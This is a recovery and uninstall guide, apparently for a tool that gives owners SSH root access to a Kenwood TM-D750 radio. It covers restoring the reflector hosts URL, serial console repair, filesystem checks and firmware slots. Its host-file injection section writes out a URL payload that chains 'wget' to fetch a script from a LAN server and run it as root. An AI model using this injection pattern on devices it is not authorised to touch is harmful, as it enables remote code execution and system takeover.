# Recovery

This page covers restoring the reflector hosts URL, removing installed files
and recovering from failures. Neither `restore-url` nor `uninstall` returns the
radio to factory condition; [Uninstall](#uninstall) says what stays.

## Quick reference

| Situation | First action |
| --- | --- |
| Radio stops answering while its memory is read | Turn it off and on, and WLAN (Menu 710) off; then run the command again |
| URL points at the laptop | `tmd750-linux restore-url` |
| Want to remove SSH access | `tmd750-linux uninstall` |
| SSH fails after a reboot | Wait for the microphone LEDs to turn off, press power if needed, then run `tmd750-linux status` |
| Radio unreachable on the network | Serial console or host-file injection |
| p19 damaged | Check it with [`e2fsck`](#checking-p19-with-e2fsck) |
| p19 full | Remove the [backups of earlier versions](#backups-of-earlier-versions) |
| Firmware update failed | Boot the v1.02 slot |
| Lost the SSH key | Rerun `tmd750-linux install` with a new key |

After a reboot or power cycle, QuickBoot shutdown can take several minutes and
the radio may stay off. Wait for the microphone LEDs to turn off, then press
the power button if the radio stays off. The installer waits at least 600
seconds (10 minutes) for SSH after a reboot.

## Choosing a backup

Use the backup made on the **same radio** immediately before the change you
want to undo. Check the firmware, date and time against your records. A
backup folder can contain files from several sessions. Restoring the oldest
file can undo unrelated changes. A later file may already contain the
unwanted change.

Keep the original file intact. Inspect a copy offline and compare known
channels and settings. If you cannot identify the right backup, avoid
writing it to the radio. A full import can replace unrelated settings.
An export generated from a partial read can contain `0xFF`
[filler bytes](testing.md#independent-usb-backup) in unread regions.

## Restore the reflector hosts URL

The installer saves the original URL before it writes the temporary one. It
restores it at the end of an install, after a failed step and after Ctrl-C. When
that does not work, or a second Ctrl-C ended the program, it prints these steps.

**With the tool (preferred).** Turn the radio off and on, turn WLAN (Menu 710)
off, connect the radio by USB and run:

```sh
tmd750-linux restore-url
```

Then turn WLAN on again. The command puts the URL that `state.json` names back
into the profile it was taken from, and saves what the radio held in
`backups/before-restore-*.d750`. The radio starts again. When the URL is back
already, the command says so and does not need the radio. Use `--state-dir` if
you installed with a custom state directory, and `--port` if the USB port is not
found automatically.

The command writes only over a temporary URL. Another one, which you have stored
since the install, stays and counts as the original one. A radio with another
serial number than the one in the state is refused; connect the right one.

A state file of version 0.1.1 can name an original URL of which the radio's
shell would run a part, for example one with a `;`, a `&` or a space. The
command does not store such a URL. It stores the factory URL in the place of the
temporary one, and ends with an error that names the original. `tmd750-repl` can
store it with `--allow-shell-commands`.

**Without the state file.** Run `tmd750-linux install` again. It recognizes the
temporary URL, also one [stored by hand](#host-file-injection-recovery), and
restores the factory one at the end:

```text
https://www.kenwood.com/jp/products/amateur/mobile/image/xlx_hostfile.txt
```

The radio's menus have no entry for the URL. For another one, use `tmd750-repl`
from the [`kenwood`](https://github.com/swiftraccoon/kenwood) repository. There
the setting is `Reflector Hosts URL`, or `Reflector Hosts URL 2` when
`Reflector Hosts URL Number` is 2; the program takes the profile in use.

**From a `.d750` backup.** The `backups` folder in the state directory can
hold several `.d750` files. The `before-install-*.d750` of the first install
holds the original URL; a `before-restore-*.d750` holds the temporary one.
Version 0.1.1 named them otherwise: its first `settings-*.d750` and
`url-write-*.d750` hold the original URL, and `url-restore-*.d750` the temporary
one. Importing a whole file changes other settings too; see
[Choosing a backup](#choosing-a-backup).

**Check the result.** `tmd750-linux status` says whether the original URL is
back. It reads the radio for that as long as the state names a temporary URL,
and goes by its record after that.

## Host-file injection recovery

The installer's root command channel comes from the radio's own XLX host
download. You can use it by hand when SSH does not work, as long as the radio
answers on USB, is on Wi-Fi and can reach a computer or server.

1. Start a small HTTP server on a computer on the same LAN. Serve a minimal
   XLX host file (for example `XLX001,127.0.0.1`), a script at `/p`, and a
   command at `/cmd`.
2. Choose a payload that fits in 96 bytes, for example:

   ```text
   http://192.168.1.10:8000/x;wget -qO /tmp/p http://192.168.1.10:8000/p;. /tmp/p
   ```

   Turn WLAN (Menu 710) off. Make a backup with `tmd750-repl`, and store the
   payload as the [URL in use](#restore-the-reflector-hosts-url). A URL with a
   `;` needs `--allow-shell-commands`:

   ```sh
   tmd750-repl --port PORT mcp backup --output backup-01
   tmd750-repl --port PORT \
     mcp settings apply --backup backup-01/report.json --apply \
     --allow-shell-commands "Reflector Hosts URL=PAYLOAD"
   ```

3. Turn WLAN on. Restart the radio or restart `ircddbgatewayd` so it downloads
   the host file. A radio restart follows the QuickBoot behavior described
   above. The `;` chain fetches and sources `/p` as root.
4. Use the script to run the commands you need, such as
   `systemctl status dropbear.service`, `cat /etc/passwd`,
   `e2fsck -fn`.
5. When you are done, turn WLAN off again and restore the original URL with a
   new backup. `tmd750-linux restore-url` does not know a URL that you stored by
   hand. The first backup has the original one:

   ```sh
   tmd750-repl mcp settings show \
     --backup backup-01/report.json "Reflector Hosts URL"
   tmd750-repl --port PORT mcp backup --output backup-02
   tmd750-repl --port PORT \
     mcp settings apply --backup backup-02/report.json --apply \
     "Reflector Hosts URL=ORIGINAL-URL"
   ```

This is the same mechanism the installer uses; see
[How it works](how-it-works.md#the-temporary-url-and-command-injection). The
script runs in the foreground of the shell that `ircddbgatewayd` started, so
end it when you are done to let `ircddbgatewayd` continue.

A related option is `tmd750-linux install --keep-url`. It leaves the
temporary URL in the radio, so the next start makes the radio contact the
laptop again. Run `tmd750-linux restore-url` when you are done.

## Serial console recovery

The radio's panel Linux exposes a serial console. The connector and settings
are described in Kenwood's service documentation. Use it when the network or
SSH is unavailable.

From the serial console you can log in as root and inspect or repair the
system:

```sh
cat /proc/mounts                 # check /etc overlay and /mnt (p19)
df -k /mnt                       # free space on p19
cat /etc/passwd                  # check root's home
ls -la /etc/dropbear             # check the bundle and key
systemctl status dropbear.service
systemctl start dropbear.service
journalctl -u dropbear.service -n 50
```

Typical repairs:

- **Dropbear not starting:** check that `/etc/dropbear/dropbear` exists and is
  executable, run
  `LD_LIBRARY_PATH=/etc/dropbear/lib /etc/dropbear/dropbear -V`, and check
  the unit and drop-in files.
- **Login with the key refused:** Dropbear looks for the key in root's home. Set
  the sixth field of the `root:` line in `/etc/passwd` to it:
  `root:x:0:0:root:/etc/dropbear/home:/bin/sh`. Leave the other fields as they
  are.
- **URL wrong:** run `tmd750-linux restore-url` over USB.
- **p19 damaged:** see the next sections.

The serial console is root-equivalent access. Anyone with physical access to
the radio and the console can log in; see [Security](security.md).

## The original files

The installer edits two files of the firmware: root's home in `/etc/passwd`, and
the [guard](#panel-profile-guard) in `/etc/profile.d/ex5240-head.sh`. Before the
first change on p19 it saves both in `state.json` on your computer, as
`original_passwd` and `original_head_profile`. A later install keeps that
record. No install makes a backup on the radio.

`uninstall` takes the edits out of the two files, and the
[manual removal](#uninstall) does it with two commands. Neither needs the
record, unless root had another home than `/home/root` before the first install.

The state directory also holds the `.d750` backups of the radio's settings, in
`backups`, and the dedicated `known_hosts` file.

### Backups of earlier versions

Version 0.2.0 and earlier made a backup on the radio at each install, in
`/etc/dropbear.backup-<timestamp>-<pid>-<counter>/`. It has a copy of
`/etc/shadow` and, after a second install, of `/etc/dropbear`, which is about
2.65 MB. Nothing uses these directories, and p19 has 50 MiB. List them over SSH
or in the serial console, and remove each by its full name:

```sh
ls -d /etc/dropbear.backup-*
rm -r /etc/dropbear.backup-<timestamp>-<pid>-<counter>
```

### A copy of p19

To keep a copy of p19 on your computer, read its files over SSH. This was not
tried on a radio:

```sh
ssh -i ~/.ssh/tmd750-linux_ed25519 root@192.168.1.42 \
  "tar -C /mnt -cf - upper" > p19.tar
```

The archive has the radio's password file and SSH host key; keep it private. Do
not copy the partition itself with `dd` while the radio runs. It is mounted, so
an image of it can be inconsistent, and writing one back damages the file
system.

## Panel profile guard

The installer puts a guard in front of `/etc/profile.d/ex5240-head.sh` so an
interactive SSH login does not start a second panel program. To take it out
manually:

```sh
sed -i '/^if ps -ef | grep -q "\[e\]x5240-Head_main" ||/d' /etc/profile.d/ex5240-head.sh
```

To apply the guard manually when the installer is unavailable, back up the
script and insert this line before all others, or after a first line that begins
with `#!`:

```sh
if ps -ef | grep -q "[e]x5240-Head_main" || grep -q " /mnt ext4 " /proc/mounts; then return; fi
```

Check the script with `sh -n /etc/profile.d/ex5240-head.sh` and verify that
`ps -ef | grep "[e]x5240-Head_main"` shows one process. Reboot if two
instances are already running.

## Checking p19 with e2fsck

If p19 fails to mount or the radio reports filesystem errors, check it
read-only from the serial console:

```sh
cat /proc/partitions
e2fsck -fn /dev/<p19-partition>
```

`-n` answers no to all questions and does not modify the filesystem, so it is
safe to run on a mounted or unmounted partition. Run the same check on the
active rootfs partition if you suspect broader corruption. To repair, unmount
p19 first (or boot a state where it is not mounted) and run `e2fsck -f` on the
partition.

The v1.03 firmware updater formats p19 automatically if its ext4 filesystem is
bad or the mount times out. That erases the SSH install but leaves the radio
working. Reinstall after the update; the installer refreshes the dedicated
`known_hosts` entry, so a new radio host key is accepted.

## Firmware slots and the v1.02 slot

The radio stores two firmware versions, v1.02 and v1.03. If a v1.03 update
fails or the radio does not start correctly after an update, the v1.02 slot
remains available. Follow the radio's firmware update or recovery procedure to
boot the v1.02 slot.

Switching slots does not touch p19, so an SSH install on p19 remains in place
across the switch. The URL field lives in the MCP image and is also preserved.
After booting v1.02, SSH should work as before; if not, rerun
`tmd750-linux install`. A reinstall restarts Dropbear and refreshes the
`known_hosts` entry.

The v1.03 updater writes several partitions (p3/p4, p6/p7, p8/p9, p11, p12,
p16/p17, p10 and p1) but not p19. The main unit writes its boot record after
the panel switches; avoid power loss during the update. See
[Firmware](firmware.md) for details.

## Uninstall

**With the tool.** Turn the radio on, connect it by USB unless the original URL
is back already, and run:

```sh
tmd750-linux uninstall
```

Over SSH it does this:

- It removes `/etc/dropbear`, the unit, the wants link, the drop-in and
  `armhf.conf`. Your own files in root's home stay in `/etc/dropbear/home`.
- It takes its edits out of `/etc/passwd` and `/etc/profile.d/ex5240-head.sh`.
  Root gets the home directory from before the first install, or `/home/root`
  when no record has it. Other changes in these files stay.
- It removes the copies of `/etc/shadow` and `/etc/ld.so.cache` that the state
  records as added. A password that you have set for root goes with the first.
- It stops Dropbear last, so that its own session gets to the end.

Then it restores the original URL, unless that is done already, and prints what
it did and what stays:

- the settings that an install can change, in Menus 651, 660, 661, 662, 664,
  710, 711, 980 and 986. The backup that it names has their earlier values.
- a copy of `/etc/shadow` or `/etc/ld.so.cache` of which no install has recorded
  that it added it, and the [backups of earlier
  versions](#backups-of-earlier-versions).
- your private key, the state file and the `.d750` backups on your computer.

If the radio does not answer over SSH within 15 seconds, the command still
restores the URL, keeps its record of the installed files and exits with 1. Run
it again when SSH works. When a first install ended before SSH did, run
`tmd750-linux install` again and then `uninstall`.

`status` and `uninstall` use the key path and SSH port recorded in the state
file, and look for the radio by its WLAN MAC address in the ARP table and at the
recorded address. `--identity`, `--ssh-port`, `--radio-ip`, `--state-dir` and
`--port`, or the matching environment variable or configuration file value,
override that. `uninstall` changes nothing when it reaches a radio with another
MAC address than the one in the state, unless `--radio-ip` names it.

**Manual removal.** If the tool cannot reach the radio, remove the changes from
the serial console:

```sh
rm -f /etc/systemd/system/dropbear.service
rm -f /etc/systemd/system/multi-user.target.wants/dropbear.service
rm -f /etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf
rm -rf /etc/dropbear
sed -i '/^root:/s|:/etc/dropbear/home:|:/home/root:|' /etc/passwd
sed -i '/^if ps -ef | grep -q "\[e\]x5240-Head_main" ||/d' /etc/profile.d/ex5240-head.sh
rm -f /etc/ld.so.conf.d/armhf.conf
systemctl daemon-reload
systemctl --no-block stop dropbear.service
```

`/home/root` is root's home in the firmware. If it was another one before the
first install, `original_passwd` in [`state.json`](#the-original-files) has it.
In an SSH session, keep the order: the last command can end the session.

The copies of `/etc/shadow` and `/etc/ld.so.cache` on p19 do no harm. Remove
them only as `/mnt/upper/shadow` and `/mnt/upper/ld.so.cache`, and only if the
installer added them; removing `/etc/shadow` itself would hide the factory file
as well. Restore the reflector hosts URL as described above. Reboot the radio
when done.

## Lost or changed SSH key

The private key is never stored on the radio, only the public key. If you lose
the private key, generate a new one by rerunning the installer with a new
path:

```sh
tmd750-linux install --identity ~/.ssh/tmd750-linux_ed25519_new
```

The installer installs the new public key and prints the new `ssh` command.
The old public key is replaced in `authorized_keys`. If you want to keep both
keys, add the old public key line to
`/etc/dropbear/home/.ssh/authorized_keys` over SSH or the serial console.

## Last resort: reinstall the firmware

If the radio does not boot normally, reinstall the firmware using Kenwood's
update procedure. The v1.03 update does not write p19, so the SSH install may
survive; if p19 was reformatted, rerun `tmd750-linux install` after the radio
boots. No firmware image is included in this repository; obtain it from
Kenwood.
